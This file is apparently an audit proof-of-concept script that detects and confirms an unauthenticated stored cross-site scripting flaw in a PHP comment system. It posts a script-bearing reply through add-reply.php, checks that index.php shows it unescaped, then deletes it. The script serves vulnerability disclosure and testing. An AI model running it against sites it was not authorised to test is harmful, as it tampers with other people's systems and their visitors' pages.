#!/usr/bin/env python3
"""
V-4 — SourceCodester Comment System Using PHP 1.0
      Unauthenticated reply creation -> Stored Cross-Site Scripting (CWE-79)

Type        : CWE-79 (stored) / CWE-306
Component   : endpoint/add-reply.php:7,8,12  ->  index.php:185,186
Affected    : 1.0 (nid 16994)
Why it works: add-reply.php inserts `replier` and `reply` from $_POST into tbl_reply with no
              session/CSRF/ownership check; index.php prints them with `<?= $replier ?>` and
              `<?= $reply ?>` without htmlspecialchars.

Modes
  default  read-only reachability probe (missing field, nothing written)
  --write  inserts one synthetic marker reply and deletes that same reply through the app.
"""
import argparse
import re
import sys
import urllib.parse
import urllib.request

MARK = "audit-v4-xss"


def http(url, data=None, timeout=20):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method="POST" if data is not None else "GET")
    req.add_header("User-Agent", "cve-poc/1.0")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--comment-id", type=int, default=2)
    ap.add_argument("--write", action="store_true")
    a = ap.parse_args()
    base = a.base_url.rstrip("/")

    st, body = http(base + "/endpoint/add-reply.php", {"replier": "probe"})
    if st in (301, 302) or "login" in body.lower()[:400]:
        print("[+] not vulnerable: login required")
        return 0
    if st != 200:
        print("[?] inconclusive: HTTP %s" % st)
        return 2
    print("[*] anonymous POST reaches add-reply.php (HTTP 200)")

    if not a.write:
        print("[?] reachable; re-run with --write on a lab instance to confirm the stored XSS")
        return 2

    payload = '<svg/onload=document.title="XSS_OK">'
    st, body = http(base + "/endpoint/add-reply.php",
                    {"tbl_comment_id": a.comment_id, "replier": MARK, "reply": payload})
    print("[*] POST add-reply -> HTTP %s" % st)
    st, page = http(base + "/index.php")
    if payload in page:
        m = re.search(r'id="reply-(\d+)"', page[page.index(payload) - 400:])
        rid = m.group(1) if m else None
        print("[1] VULNERABLE: stored reply payload echoed unescaped in index.php")
        print("    raw: %s" % page[page.index(payload) - 120:page.index(payload) + len(payload) + 20].replace("\n", " "))
        if rid:
            st2, _ = http(base + "/endpoint/delete-reply.php?reply=" + rid)
            print("[*] cleanup: delete-reply.php?reply=%s -> HTTP %s" % (rid, st2))
        return 1
    print("[?] payload stored but not found in index.php")
    return 2


if __name__ == "__main__":
    sys.exit(main())
